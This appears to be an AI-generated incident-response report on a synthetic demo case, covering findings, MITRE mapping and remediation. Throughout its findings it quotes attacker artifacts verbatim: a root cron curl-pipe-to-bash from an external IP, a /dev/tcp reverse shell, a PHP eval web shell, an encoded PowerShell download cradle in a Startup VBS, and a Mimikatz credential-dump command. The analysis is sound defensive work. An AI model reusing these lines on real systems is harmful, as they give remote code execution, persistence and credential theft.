# DFIR Investigation Report — Demo Incident — Synthetic Multi-Artifact Case

All evidence validated and the register is finalised (28 findings: 4 critical confirmed, 8 high confirmed/open, 11 medium open for validation, 5 dismissed as provisioning noise). Here is my report.

---

# DFIR Investigation Report — Demo Incident — Synthetic Multi-Artifact Case

## Executive Summary

The acquired evidence contains an unambiguous, multi-vector attacker foothold. Three artifacts are confirmed critical by direct content review: a root cron job that re-downloads and pipes a script into `bash` every five minutes from `185.220.101.1` [F-19/F-23], a `bash /dev/tcp` reverse shell targeting the same host on TCP/4444 [F-20/F-24], and this is corroborated by a matching `beacon callback 185.220.101.1:4444` string recovered from the memory image [F-26]. Alongside these sit a one-line PHP web shell (`eval($_POST["cmd"])`), an attacker SSH key labelled `attacker@evil`, and a Startup-folder VBS that launches hidden-window encoded PowerShell whose Base64 payload decodes to `IEX (New-Object Net.WebClient)` [F-25, F-22, F-21, F-17]. A Mimikatz `sekurlsa::logonpasswords` command line was also recovered from memory, so credentials usable on the affected hosts must be treated as compromised [F-18].

Confidence in the malicious nature of the disk and memory artifacts is high; confidence in *scope and timing* is low. The three evidence items do not form one coherent host: the disk image is an Ext4 filesystem that also contains Windows paths and a byte-identical copy of the standalone Security.evtx, and every disk file carries the identical mtime `2026-12-28T17:22:15Z` — roughly ten years after the event-log window, and unusable as a timeline anchor [F-28]. The 2,261-record Windows Security log belongs to a different activity set entirely (a standalone WORKGROUP VMware lab VM, host `WIN-03DLIIOFRRA`, local accounts `fsir` and `archir`, no external logons, zero hits for any attacker indicator). The account-creation and group-membership detections in that log are therefore downgraded to *medium — needs change-management validation* rather than treated as confirmed attack steps.

**Top three actions:** (1) Block `185.220.101.1` and `cdn.evil-update.xyz` at DNS and egress, then hunt firewall/proxy/DNS logs to identify every host that contacted them. (2) Rebuild, do not clean, the Linux host holding the web shell and cron implant, and rotate all credentials, SSH keys and application secrets reachable from it. (3) Re-acquire the affected Windows hosts natively — with real file timestamps, `$MFT`/`$UsnJrnl`, PowerShell script-block logging and process-creation auditing — because the current image cannot support a defensible timeline.

## Scope, Evidence & Reliability

| Ref | Evidence | Parser status | Time range | Notes |
|---|---|---|---|---|
| evidence:1 | `security.evtx` (2.1 MB) | completed | 2016-07-08T18:12:51Z → 2017-04-14T01:21:10Z | Security channel only, 2,261 records, 31 distinct event IDs. No 4688/Sysmon/4104/Defender telemetry. |
| evidence:2 | `demo_win.dd` (90 MB, raw) | completed | file mtimes all `2026-12-28T17:22:15Z` (unusable) | One Ext4 partition (evidence:2#0). `mmls` returned no partition table (tool:2). 35 files, 8 extracted. Mixed Linux + Windows paths. |
| evidence:3 | `demo.mem` (512 KB, raw) | completed_with_warnings | none (string offsets only) | **Not a parseable memory image.** pslist, cmdline, netscan, malfind and info all failed (tool:7–tool:11); Linux plugins also fail. Only 3 raw string hits plus IOC extraction (tool:12) are usable. |

Reliability notes: (a) `shell.php`, `updater.vbs`, `authorized_keys`, `/etc/cron.d/backup` and `/tmp/drop.sh` were all read in full and their contents drive the confirmed findings; (b) disk timestamps are an image-construction artifact and are *not* used for ordering [F-28]; (c) the EVTX log's own integrity is affected by 36 event-log service stop/start cycles (1100, e.g. evtx:38) and one dropped-audit event (1101, evtx:2198), and by VMware Tools clock changes — notably an exact +4-hour jump at evtx:143 (`PreviousTime` 18:16:31 → `NewTime` 22:16:31) — so intervals across that jump are unreliable; (d) the EVTX is byte-identical to `/Windows/System32/winevt/Logs/Security.evtx` on the disk image (disk:35), which is why extraction was skipped (tool:4).

## Attack Narrative & Timeline

**Observed facts**

*Activity set A — Windows event log (host `WIN-03DLIIOFRRA`, WORKGROUP, VMware guest):*
- **2016-07-08 18:12:51Z** — fresh OS build: built-in group creation (4731, evtx:4, 6, 8, 10, 12, 14), service logons by SYSTEM/NETWORK SERVICE/LOCAL SERVICE.
- **18:14:43–18:14:59Z** — Administrator attribute change by computer account `37L4247F27-25$` (evtx:33); event-log service shut down (evtx:38). This is the last record under the old hostname.
- **18:15:19Z** — Windows starts as `WIN-03DLIIOFRRA` (4608, evtx:43) — the host was renamed during the build.
- **18:15:23Z** — within 31 ms: `fsir` created and enabled, added to the global group and to `Users`, password set, added to `Administrators` (evtx:50–58), all by `WIN-03DLIIOFRRA$` in SYSTEM context.
- **18:15:50Z** — 14 group-rename events (4781, evtx:80–119) plus Administrator and Guest attribute changes (evtx:121–124).
- **22:16:31Z** — VMware Tools advances the guest clock by exactly 4 hours (evtx:143).
- **22:23:19Z** — `fsir` creates a second local account, `archir`, and adds it to `Users` (evtx:181–187).
- **2016-07-09 22:25:47Z** — `fsir` adds `archir` to `Administrators` (evtx:752); four minutes later `fsir` removes *itself* from `Administrators` (4733, evtx:760).
- **2016-07-16 00:18:31Z** — `archir` re-adds `fsir` to `Administrators` (evtx:821); 00:37:38Z `fsir` is added to `Performance Log Users` (evtx:917); 00:44Z, 102 × 5058/5061 cryptographic key operations by SYSTEM via `ncrypt.dll` (evtx:918).
- **2016-07-08 → 2016-07-23** — 620 × 4907 "auditing settings on object changed" events (e.g. evtx:2010–2019, all `poqexec.exe` applying SACLs to `WindowsPowerShell` files) and 620+ audit-policy events, consistent with audit-policy experimentation on a test VM.
- **2016-07-09 → 2017-04-14** — interactive console logons by `fsir` from 127.0.0.1 (evtx:2213, evtx:2258) with SeDebugPrivilege-class token privileges (evtx:2215); no logon anywhere in the log originates from a non-loopback address.

*Activity set B — malicious artifacts (user profile `alice`, no usable timestamps):*
- `/var/www/html/shell.php` — `<?php eval($_POST["cmd"]); ?>` (disk:28) [F-25].
- `/etc/cron.d/backup` — `*/5 * * * * root curl -fsSL http://185.220.101.1/update.sh | bash` (disk:20) [F-19/F-23].
- `/tmp/drop.sh` — `bash -i >& /dev/tcp/185.220.101.1/4444 0>&1` (disk:24) [F-20/F-24].
- `/home/alice/.ssh/authorized_keys` — ed25519 key commented `attacker@evil` (disk:16) [F-22].
- `…/Start menu/Programs/Startup/updater.vbs` — `CreateObject("WScript.Shell").Run "powershell -nop -w hidden -enc SQBFAFgA", 0` (disk:10) → decodes to `IEX` [F-21/F-17].
- Memory (evidence:3): `powershell.exe -NoP -W hidden -EncodedCommand …` → `IEX (New-Object Net.WebClient)` (strhit:1); `powershell.exe -enc SQBFAFgA` (strhit:3); `mimikatz.exe "sekurlsa::logonpasswords" exit` (strhit:2); `beacon callback 185.220.101.1:4444?`, `http://cdn.evil-update.xyz/stage2.bin`, `http://185.220.101.1/payload.ps1` (ioc:612, ioc:615–617) [F-18, F-26, F-27].

**Hypotheses (explicitly not established)**
- H1: The web shell was the initial access point, followed by shell execution, credential theft, then Linux and Windows persistence. *Supporting:* web shell + reverse shell + cron + Startup VBS + mimikatz coexist in the same evidence set. *Not provable here:* no web access logs, no process execution telemetry, no timestamps.
- H2: The two activity sets are unrelated (test/lab VM log shipped alongside a separate compromised Linux/Windows image). *Supporting:* no shared user, hostname, path, IP or hash between them; EVTX has zero hits for `alice`, `185.220.101.1`, `mimikatz` and `evil`; the malicious files' user `alice` never appears in the log. I consider this the more likely reading of the account-management findings [F-28].
- H3: The Windows account provisioning was unauthorised admin persistence. *Not discarded* — it is exactly the right shape, but the SYSTEM-context actor, the single-millisecond scripted sequence, the fresh-build/rename context and the later self-removal from `Administrators` all favour legitimate lab administration. Requires change-management records.

## Key Findings

**Confirmed — critical (implant cluster)**
- **[F-19] / [F-23]** Shell download piped to interpreter / cron persistence (critical, high) — root cron re-downloads and executes `http://185.220.101.1/update.sh` every 5 minutes; masqueraded as a backup job (disk:20, ioc:614).
- **[F-20] / [F-24]** Linux reverse shell (critical, high) — `/tmp/drop.sh` opens an interactive bash session to `185.220.101.1:4444` using `/dev/tcp` (disk:24).

**Confirmed — high**
- **[F-17]** Encoded/in-memory PowerShell (high, high) — Base64 decodes to `IEX (New-Object Net.WebClient)`; same stub present in memory and in the Startup script (strhit:1, strhit:3, disk:10).
- **[F-21]** Startup-folder persistence `updater.vbs` (high, high) — hidden-window encoded PowerShell at every logon (disk:10).
- **[F-25]** Web shell `/var/www/html/shell.php` (high, high) — full content confirms `eval($_POST["cmd"])` (disk:28).
- **[F-22]** Rogue SSH key in `authorized_keys` (high, high) — key comment `attacker@evil` (disk:16).
- **[F-26]** Cross-artifact C2 indicator `185.220.101.1` (high, high) — present in disk *and* memory: reverse shell, cron, `payload.ps1`, beacon string (ioc:612/614/617, disk:20, disk:24).
- **[F-27]** Second-stage staging channel (high, *medium* confidence — new) — `cdn.evil-update.xyz/stage2.bin` and `185.220.101.1/payload.ps1` exist only in memory, so the disk under-reports the infrastructure (ioc:615–617, strhit:1).
- **[F-18]** Credential dumping string (high, *medium* confidence — downgraded from critical) — Mimikatz `sekurlsa::logonpasswords` command line present in memory, but the memory image is unparseable so execution, process lineage and any recovered secrets are unconfirmed (strhit:2).

**Open — medium, needs validation (Windows account cluster)**
- **[F-2], [F-3], [F-4], [F-6]** creation/enabling/baseline group membership of `fsir`; **[F-8]** `fsir` → Administrators (evtx:58, evtx:821, and self-removal evtx:760); **[F-10], [F-11], [F-12], [F-14]** creation of `archir` by `fsir`; **[F-15]** `archir` → Administrators (evtx:752); **[F-16]** `fsir` → Performance Log Users (evtx:917). All downgraded from *high* to *medium*: the only actor is the machine account in SYSTEM context on a freshly built WORKGROUP VMware VM, with no external logon and no attacker indicator anywhere in the log.

**Open — low**
- **[F-28]** Evidence-integrity/correlation gap (low, high) — mixed-OS Ext4 image, uniform unusable mtimes, EVTX duplicated from the image, and no shared indicator between the log and the implants.

**Dismissed (5)** — [F-1], [F-5], [F-7], [F-9], [F-13]: attribute-change and password-set events emitted inside the same millisecond-scale provisioning sequence as the account creations; recorded as byproducts in F-2/F-10, not independent adversarial actions.

## MITRE ATT&CK Mapping

| Technique | Name | Evidence |
|---|---|---|
| T1505.003 | Web Shell | [F-25] disk:28 |
| T1059.004 | Command & Scripting: Unix Shell | [F-19], [F-20], [F-24] disk:20, disk:24 |
| T1053.003 | Scheduled Task/Job: Cron | [F-23] disk:20 |
| T1136.001 | Create Account: Local Account | [F-2], [F-10] evtx:51, evtx:182 |
| T1098 / T1098.004 | Account Manipulation / SSH Authorized Keys | [F-8], [F-15], [F-22] evtx:58, evtx:752, disk:16 |
| T1547.001 | Boot/Logon Autostart: Startup Folder | [F-21] disk:10 |
| T1059.001 | Command & Scripting: PowerShell | [F-17] strhit:1, strhit:3, disk:10 |
| T1027 | Obfuscated/Encoded Information | [F-17] strhit:1 |
| T1003.001 | OS Credential Dumping: LSASS Memory | [F-18] strhit:2 |
| T1105 | Ingress Tool Transfer | [F-19], [F-27] disk:20, ioc:616, ioc:617 |
| T1071.001 | Application Layer Protocol: Web Protocols | [F-26], [F-27] ioc:612, ioc:615 |
| T1571 | Non-Standard Port (TCP/4444) | [F-26], [F-20] disk:24, ioc:612 |
| T1078.002 | Valid Accounts: Domain Accounts | [F-8], [F-15] evtx:58, evtx:752 (unvalidated) |

## Recommendations

1. **Block and hunt the infrastructure (immediate).** Deny `185.220.101.1` and `cdn.evil-update.xyz` at egress firewall and DNS resolver; then query proxy/DNS/firewall logs across the full retention window for both indicators and for `update.sh`, `payload.ps1`, `stage2.bin` to find every contacting host and the true first/last contact times [F-26, F-27].
2. **Contain and rebuild, do not clean.** The host with `/etc/cron.d/backup` and `/tmp/drop.sh` re-established access every five minutes; imaging is cheaper than assurance [F-19, F-20, F-23]. Isolate it now and preserve before rebuild.
3. **Credential reset.** Treat every credential usable on that host as compromised: local accounts, service accounts, any SSH keys in `authorized_keys`, and all application/database secrets reachable from the web root (the web shell runs as the web user) [F-18, F-22, F-25]. Remove the `attacker@evil` key from every host it reached.
4. **Eradicate the Windows footholds.** Delete `updater.vbs` from the Startup folder, audit all Startup/Run entries for user `alice`, and add AppLocker/WDAC rules blocking `wscript`/`cscript` and encoded PowerShell arguments [F-17, F-21].
5. **Close the account question.** Obtain change-management and lab-ownership records for host `WIN-03DLIIOFRRA` and for the creation of `fsir` and `archir`. If unauthorised, disable both, audit local Administrators on all hosts for the same pattern, and treat the host as compromised [F-2 … F-16].
6. **Re-acquire evidence properly.** Collect the Windows volume natively (`$MFT`, `$UsnJrnl`, real timestamps), enable 4688 process creation, PowerShell script-block logging (4104) and Sysmon (including EID 10 LSASS access), and capture a full memory image — the current 512 KB image cannot be analysed [F-28, F-18].
7. **Detection engineering.** Alert on cron/authorized_keys/Startup-folder writes, `/dev/tcp` reverse-shell patterns, encoded PowerShell, and outbound connections to non-standard high ports (4444).

## Evidence Gaps & Limitations

- **Memory evidence is effectively unusable.** All Volatility Windows plugins failed (`windows.info/pslist/cmdline/netscan/malfind`, tool:7–tool:11) and Linux plugins fail too, because the 512 KB image is not a valid kernel memory image. Every memory-based conclusion (F-17, F-18, F-26, F-27) rests on raw string extraction only — no processes, no sockets, no injection evidence, no owning user.
- **No process-execution or script-block telemetry** anywhere in the case: no 4688, no Sysmon, no 4104, no Defender, no AMSI. Execution of `drop.sh`, `shell.php`, `updater.vbs` and Mimikatz is inferred from artifact presence, not observed.
- **No runtime logs from the compromised Linux host**: no web server access logs (so the upload vector and web-shell invocation history are unknown), no `/var/log/auth.log` (so SSH key use and reverse-shell sessions are unknown), no shell history, no systemd journal, no `psacct`.
- **Timestamp integrity.** All 35 disk entries share the single mtime `2026-12-28T17:22:15Z`, so no disk-based timeline is possible [F-28]. The EVTX clock was also stepped by +4 hours at evtx:143, and 36 event-log service restarts (1100) plus one audit-drop event (evtx:2198) mean log continuity is not guaranteed.
- **Parser issues:** `mmls` found no partition table (tool:2); disk-extracted `Security.evtx` extraction skipped as a duplicate of evidence:1 (tool:4); the memory warnings recorded against evidence:3 are unresolved.
- **Unexplained artifact:** deleted file `/root/old_notes.txt` (22 bytes, disk:22) was not extractable and was not analysed.
- **Unvalidated hypotheses:** whether the Windows `fsir`/`archir` account activity is authorised; whether the two activity sets belong to one incident or two; whether the staging URLs were ever fetched; and whether any credential material was actually exfiltrated. No plaintext credentials were recovered or reproduced in this report.
- **Possible lab/synthetic content:** `attacker@evil` and the placeholder-looking key body, the `"beacon callback …?"` phrasing, and the mixed Ext4/Windows filesystem all suggest the evidence may be partly constructed — which limits attribution to real-world infrastructure.

---

# Appendix A — Validated Findings Register

All findings below were generated or updated through the evidence-reference gate. Open/confirmed findings require analyst review before action.

### [F-19] Shell download piped to interpreter
**Severity:** CRITICAL · **Confidence:** high · **Status:** confirmed · **Category:** execution · **Source:** rule · **ATT&CK:** T1059.004 (Unix Shell), T1105 (Ingress Tool Transfer)

CONFIRMED by content review. This is the same file as F-23 (cron persistence).

- Path: `/etc/cron.d/backup` (66 bytes, extracted to artifacts/disk/ev_2/p0/34_backup)
- Full content: `*/5 * * * * root curl -fsSL http://185.220.101.1/update.sh | bash`

Analysis: a root-owned cron job executes every 5 minutes, downloading a script from the external IP 185.220.101.1 over HTTP (no TLS, no integrity check) and piping it straight into `bash`. This is a re-download/beacon persistence mechanism for remote code execution; it also provides a recurring retry channel that will re-establish access even if other implants are removed.

Caveats: filename `/etc/cron.d/backup` masquerades as maintenance activity. Whether the URL was ever successfully fetched cannot be determined — no HTTP/proxy logs are present in the evidence set.

**Recommendation:** Remove /etc/cron.d/backup and reload cron; block 185.220.101.1 at egress; assume the host was repeatedly re-compromised while this entry existed — full rebuild recommended.

**Evidence refs:** `disk:20`, `ioc:614`, `ioc:612`

| Ref | Resolved evidence |
|---|---|
| `disk:20` | Disk file [persistence] /etc/cron.d/backup (66 bytes) |
| `ioc:614` | IOC url=http://185.220.101.1/update.sh (occurrences: 1) |
| `ioc:612` | IOC ipv4=185.220.101.1 (occurrences: 3) |

### [F-20] Linux reverse shell one-liner
**Severity:** CRITICAL · **Confidence:** high · **Status:** confirmed · **Category:** execution · **Source:** rule · **ATT&CK:** T1059.004 (Unix Shell), T1071.001 (T1071.001)

CONFIRMED by content review. Same file as F-24 (/tmp/drop.sh).

- Path: `/tmp/drop.sh` (56 bytes, extracted to artifacts/disk/ev_2/p0/42_drop.sh)
- Full content:
```
#!/bin/bash
bash -i >& /dev/tcp/185.220.101.1/4444 0>&1
```

Analysis: interactive bash reverse shell connecting to 185.220.101.1 on TCP/4444, using the bash `/dev/tcp` feature (no external binaries required). Executing it would give the remote operator a shell on the host. This endpoint matches the "beacon callback 185.220.101.1:4444" string found in memory (ioc:612 occurrence, tool:12) — the same IP is also used by the cron re-download entry (disk:20), indicating one operator infrastructure.

Caveats: no process execution telemetry exists for this host (no Volatility process list, no Linux audit/psacct, no shell history), so execution of drop.sh cannot be confirmed — only its presence.

**Recommendation:** Kill any established session to 185.220.101.1:4444, block the IP at egress/firewall, preserve /tmp/drop.sh, and treat any credentials or keys present on the host as compromised.

**Evidence refs:** `disk:24`, `ioc:612`

| Ref | Resolved evidence |
|---|---|
| `disk:24` | Disk file [suspicious_script] /tmp/drop.sh (56 bytes) |
| `ioc:612` | IOC ipv4=185.220.101.1 (occurrences: 3) |

### [F-23] Suspicious cron persistence: /etc/cron.d/backup
**Severity:** CRITICAL · **Confidence:** high · **Status:** confirmed · **Category:** persistence · **Source:** rule · **ATT&CK:** T1053.003 (Cron)

CONFIRMED — this is the persistence mechanism underlying F-19. See F-19 for full content: `/etc/cron.d/backup` contains `*/5 * * * * root curl -fsSL http://185.220.101.1/update.sh | bash`.

Filename masquerading as a backup job, root execution context, 5-minute interval, remote HTTP payload. Confirms both cron persistence (T1053.003) and ingress-tool-transfer->interpreter execution (T1105/T1059.004).

**Recommendation:** Review the referenced content and author; correlate with logon events around the file's modification time and remove unauthorized changes.

**Evidence refs:** `disk:20`, `ioc:614`

| Ref | Resolved evidence |
|---|---|
| `disk:20` | Disk file [persistence] /etc/cron.d/backup (66 bytes) |
| `ioc:614` | IOC url=http://185.220.101.1/update.sh (occurrences: 1) |

### [F-24] Script in a temporary/user-writable directory: /tmp/drop.sh
**Severity:** CRITICAL · **Confidence:** high · **Status:** confirmed · **Category:** execution · **Source:** rule · **ATT&CK:** T1059.004 (Unix Shell), T1071.001 (T1071.001)

CONFIRMED — this is the same file as F-20 (/tmp/drop.sh) that implements the reverse-shell one-liner to 185.220.101.1:4444. Location /tmp (world-writable, non-persistent) is consistent with a staged payload dropped before execution. Stored in a user-writable directory with executable script interpreter header.

**Recommendation:** Inspect the extracted file, hash it against threat intelligence, and correlate its timestamp with execution evidence in EVTX/memory.

**Evidence refs:** `disk:24`, `ioc:612`

| Ref | Resolved evidence |
|---|---|
| `disk:24` | Disk file [suspicious_script] /tmp/drop.sh (56 bytes) |
| `ioc:612` | IOC ipv4=185.220.101.1 (occurrences: 3) |

### [F-17] Encoded or in-memory PowerShell execution
**Severity:** HIGH · **Confidence:** high · **Status:** confirmed · **Category:** execution · **Source:** rule · **ATT&CK:** T1059.001 (PowerShell), T1027 (Obfuscated Files or Information), T1105 (Ingress Tool Transfer), T1547.001 (Registry Run Keys / Startup Folder)

CONFIRMED. Three independent sources show encoded PowerShell, and the Base64 payloads decode to a download cradle.

1. `strhit:1` (memory evidence:3, offset 70445): `powershell.exe -NoP -W hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA`
   - Base64/UTF-16LE decode = `IEX (New-Object Net.WebClient)` — an in-memory web-download / execution primitive (Invoke-Expression over Net.WebClient), the classic PowerShell download cradle.
2. `strhit:3` (memory evidence:3, offset 133729): `powershell.exe -enc SQBFAFgA` → decodes to `IEX`.
3. `disk:10` `/Users/alice/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/updater.vbs` (79 bytes) contains:
   `CreateObject("WScript.Shell").Run "powershell -nop -w hidden -enc SQBFAFgA", 0`
   i.e. a hidden-window WScript launcher that fires the same encoded PowerShell at user logon.

Analysis: hidden-window + encoded + in-memory download is high-fidelity living-off-the-land execution. The matching payload in a Startup-folder script and in volatile memory ties the persistence artifact to an execution attempt. `-enc SQBFAFgA` alone is a stub (just "IEX"), which suggests the real logic was supplied interactively or by a second stage not captured in this evidence.

Caveats: the memory image (evidence:3, 512 KB) is not a parseable kernel memory image — the indicators come from raw string extraction only, so the originating process, parent process and user context cannot be established. No 4688/Sysmon process-creation events and no PowerShell script-block logging (4104) exist in the evidence set to corroborate execution.

**Recommendation:** Force PowerShell Constrained Language Mode / AppLocker-WDAC script rules, enable script-block logging (4104) and process creation (4688) auditing, and treat the host as compromised — pivot on the decoded cradle to locate the second-stage URL.

**Evidence refs:** `disk:10`, `strhit:1`, `strhit:3`

| Ref | Resolved evidence |
|---|---|
| `disk:10` | Disk file [persistence] /Users/alice/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/updater.vbs (79 bytes) |
| `strhit:1` | Memory string (encoded_powershell @ offset 70445): powershell.exe -NoP -W hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA |
| `strhit:3` | Memory string (encoded_powershell @ offset 133729): powershell.exe -enc SQBFAFgA |

### [F-18] Credential dumping activity
**Severity:** HIGH · **Confidence:** medium · **Status:** confirmed · **Category:** credential_access · **Source:** rule · **ATT&CK:** T1003 (OS Credential Dumping), T1003.001 (LSASS Memory), T1003.003 (NTDS)

PARTIALLY VALIDATED — malicious credential-dumping intent supported by artifact content, but execution is NOT corroborated.

Observed: `strhit:2` (memory evidence:3, offset 298426): `mimikatz.exe "sekurlsa::logonpasswords" exit` — a Mimikatz command line targeting LSASS logon secrets (T1003.001).

What is missing: Volatility pslist/cmdline/netscan/malfind all failed against evidence:3 (tool:7–tool:11, "unable to validate plugin requirements") because the 512 KB image is not a valid kernel memory image. Consequently there is no process record, no parent/child relationship, no LSASS handle or injected-region evidence, and no hash for a mimikatz binary. No process-creation logging (4688), Sysmon, Defender or AMSI telemetry exists in this case to show the tool actually ran.

Assessment: the string proves that a Mimikatz sekurlsa command line was present in the captured memory fragment; it does not by itself prove successful credential theft. Severity reduced from critical to high and confidence from high to medium for that reason. Because the string is highly specific (no benign explanation for `sekurlsa::logonpasswords` alongside a reverse shell and encoded PowerShell on the same case), it should be treated as a credible credential-access attempt.

Note: credential material itself was not recovered/enumerated from any artifact in this case; no plaintext passwords or hashes are reproduced here.

**Recommendation:** Reset all credentials that were cached or usable on the affected host(s), including local administrator, service accounts and any domain accounts that logged on; rotate SSH keys and application secrets; add LSASS-access detection (Sysmon EID 10) and Credential Guard going forward.

**Evidence refs:** `strhit:2`

| Ref | Resolved evidence |
|---|---|
| `strhit:2` | Memory string (credential_dumping @ offset 298426): mimikatz.exe "sekurlsa::logonpasswords" exit |

### [F-21] Suspicious Windows Startup folder persistence: /Users/alice/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/updater.vbs
**Severity:** HIGH · **Confidence:** high · **Status:** confirmed · **Category:** persistence · **Source:** rule · **ATT&CK:** T1547.001 (Registry Run Keys / Startup Folder)

CONFIRMED by content review.

- Path: `/Users/alice/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/updater.vbs` (79 bytes, not deleted, extracted to artifacts/disk/ev_2/p0/22_updater.vbs)
- Full content: `CreateObject("WScript.Shell").Run "powershell -nop -w hidden -enc SQBFAFgA", 0`
- Decoded argument `SQBFAFgA` = `IEX` (UTF-16LE Base64) — identical to the encoded stub recovered from memory (strhit:3), i.e. the Startup script and the volatile artifact carry the same payload.

Analysis: a WScript launcher placed in the user's Startup folder runs hidden-window encoded PowerShell at every interactive logon (T1547.001 → T1059.001). The innocuous filename "updater.vbs" is consistent with masquerading. The `, 0` argument hides the PowerShell window.

Caveats: the file mtime (2026-12-28T17:22:15Z) is uniform across the whole image and unusable as a timeline anchor. The affected user profile is `alice`, but no Windows Security log activity for `alice` exists in the evidence set (lookup for "alice" returns 0 EVTX records), so the logon session and execution history cannot be dated.

**Recommendation:** Remove updater.vbs from the Startup folder, review all Startup-folder and Run-key entries for user alice, and reset Alice's credentials. Restrict WScript/CScript execution via AppLocker.

**Evidence refs:** `disk:10`, `strhit:3`

| Ref | Resolved evidence |
|---|---|
| `disk:10` | Disk file [persistence] /Users/alice/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/updater.vbs (79 bytes) |
| `strhit:3` | Memory string (encoded_powershell @ offset 133729): powershell.exe -enc SQBFAFgA |

### [F-22] Suspicious SSH authorized_keys entry: /home/alice/.ssh/authorized_keys
**Severity:** HIGH · **Confidence:** high · **Status:** confirmed · **Category:** persistence · **Source:** rule · **ATT&CK:** T1098.004 (SSH Authorized Keys)

CONFIRMED by content review.

- Path: `/home/alice/.ssh/authorized_keys` (62 bytes, extracted to artifacts/disk/ev_2/p0/38_authorized_keys)
- Full content: `ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExampleKey attacker@evil`

Analysis: an attacker-controlled ed25519 public key is added to alice's authorized_keys, granting key-based SSH access to the host independent of password changes (T1098.004 / T1098). The embedded comment "attacker@evil" is a strong indicator of deliberate, non-legitimate insertion.

Caveats: the key string looks synthetic/placeholder ("IExampleKey"), so it may be a lab-generated artifact rather than a real operational key. Also, key material alone does not prove the attacker successfully authenticated — no auth.log/sshd logs were recovered, so no SSH session evidence exists. The uniform 2026-12-28 image mtime cannot be used to date the insertion.

**Recommendation:** Remove the attacker key from authorized_keys, rotate alice's SSH keys and any credentials pasted/present on the host, and review authorized_keys on all reachable Linux hosts for the same key.

**Evidence refs:** `disk:16`

| Ref | Resolved evidence |
|---|---|
| `disk:16` | Disk file [persistence] /home/alice/.ssh/authorized_keys (62 bytes) |

### [F-25] Potential web shell: /var/www/html/shell.php
**Severity:** HIGH · **Confidence:** high · **Status:** confirmed · **Category:** persistence · **Source:** rule · **ATT&CK:** T1505.003 (Web Shell), T1059 (Command and Scripting Interpreter)

CONFIRMED by content review of the extracted file.

- Path: `/var/www/html/shell.php` (30 bytes, not deleted, extracted to artifacts/disk/ev_2/p0/46_shell.php)
- Full content: `<?php eval($_POST["cmd"]); ?>`
- This is a functional one-line PHP web shell: it takes attacker-supplied POST parameter `cmd` and passes it directly to `eval()` (arbitrary PHP execution).

Why it matters: web-accessible code execution primitive; standard post-exploitation foothold after a web application compromise. The minimal/obfuscation-free body is typical of a deliberately dropped shell.

Caveats: the file modification time (2026-12-28T17:22:15Z) is identical for every file on this image and is therefore an image-creation artifact, not an incident timestamp. No web server access logs (.e.g /var/log/apache2, /var/log/nginx) were recovered from the image, so the upload vector and invocation history cannot be established from this evidence.

**Recommendation:** Preserve shell.php and hash it for threat intel; notify the web application owner; hunt for the upload vector in web access logs on the production host; remove the file and rotate all application/DB secrets reachable from the web root.

**Evidence refs:** `disk:28`

| Ref | Resolved evidence |
|---|---|
| `disk:28` | Disk file [webshell] /var/www/html/shell.php (30 bytes) |

### [F-26] Cross-artifact network indicator: 185.220.101.1
**Severity:** HIGH · **Confidence:** high · **Status:** confirmed · **Category:** correlation · **Source:** rule · **ATT&CK:** T1071 (Application Layer Protocol), T1071.001 (T1071.001), T1571 (Non-Standard Port), T1105 (Ingress Tool Transfer)

CONFIRMED and upgraded — 185.220.101.1 is a shared command-and-control / staging endpoint present in both disk and memory evidence.

Occurrences (not visible in EVTX; 0 hits there):
- disk:24 `/tmp/drop.sh` — `bash -i >& /dev/tcp/185.220.101.1/4444 0>&1` (reverse shell, port 4444)
- disk:20 `/etc/cron.d/backup` — `curl -fsSL http://185.220.101.1/update.sh | bash` (re-download every 5 min)
- memory strhit/tool:12 offset 400436 — `beacon callback 185.220.101.1:4444?`
- memory strhit/tool:12 offset 444299 — `http://185.220.101.1/payload.ps1` (ioc:617)

Related infrastructure on the same campaign: `cdn.evil-update.xyz` / `http://cdn.evil-update.xyz/stage2.bin` (ioc:615, ioc:616, memory offset 420617).

Analysis: the same IP serves three roles — interactive C2 (TCP/4444), recurring payload delivery (update.sh), and Windows PowerShell payload hosting (payload.ps1). Cross-artifact corroboration across disk and memory (independent evidence items evidence:2 and evidence:3) rules out a single-source coincidence and confirms malicious infrastructure contact. The port-4444 beacon string in memory further indicates a live callback configuration at the time of capture.

Caveats: the memory image is string-only (not parseable), so no socket/connection corroboration; and the IP is a public address, so historical external communications (proxy/firewall egress logs) should be retrieved to date first/last contact.

**Recommendation:** Block 185.220.101.1 and cdn.evil-update.xyz at all egress points, then hunt firewall/proxy/DNS logs for the full retention window to identify every host that resolved or contacted them and establish first/last contact.

**Evidence refs:** `ioc:612`, `evidence:2`, `evidence:3`, `ioc:614`, `ioc:617`, `disk:20`, `disk:24`

| Ref | Resolved evidence |
|---|---|
| `ioc:612` | IOC ipv4=185.220.101.1 (occurrences: 3) |
| `evidence:2` | Evidence #2 disk demo_win.dd sha256=06084e8277b7ba8d2bbaa35a… status=completed |
| `evidence:3` | Evidence #3 memory demo.mem sha256=9d056111b83540651facf31a… status=completed_with_warnings |
| `ioc:614` | IOC url=http://185.220.101.1/update.sh (occurrences: 1) |
| `ioc:617` | IOC url=http://185.220.101.1/payload.ps1 (occurrences: 1) |
| `disk:20` | Disk file [persistence] /etc/cron.d/backup (66 bytes) |
| `disk:24` | Disk file [suspicious_script] /tmp/drop.sh (56 bytes) |

### [F-27] Second-stage payload staging URLs and C2 beacon configuration in memory
**Severity:** HIGH · **Confidence:** medium · **Status:** open · **Category:** command_and_control · **Source:** agent · **ATT&CK:** T1105 (Ingress Tool Transfer), T1071.001 (T1071.001), T1571 (Non-Standard Port)

Not covered by any existing finding: in addition to the 185.220.101.1 indicators captured on disk, the memory image (evidence:3) contains a separate second-stage delivery channel and an explicit C2 callback string.

Observed strings (all from raw ASCII string extraction of evidence:3, tool:12):
- offset 420617: `http://cdn.evil-update.xyz/stage2.bin` (ioc:615 domain `cdn.evil-update.xyz`, ioc:616 URL)
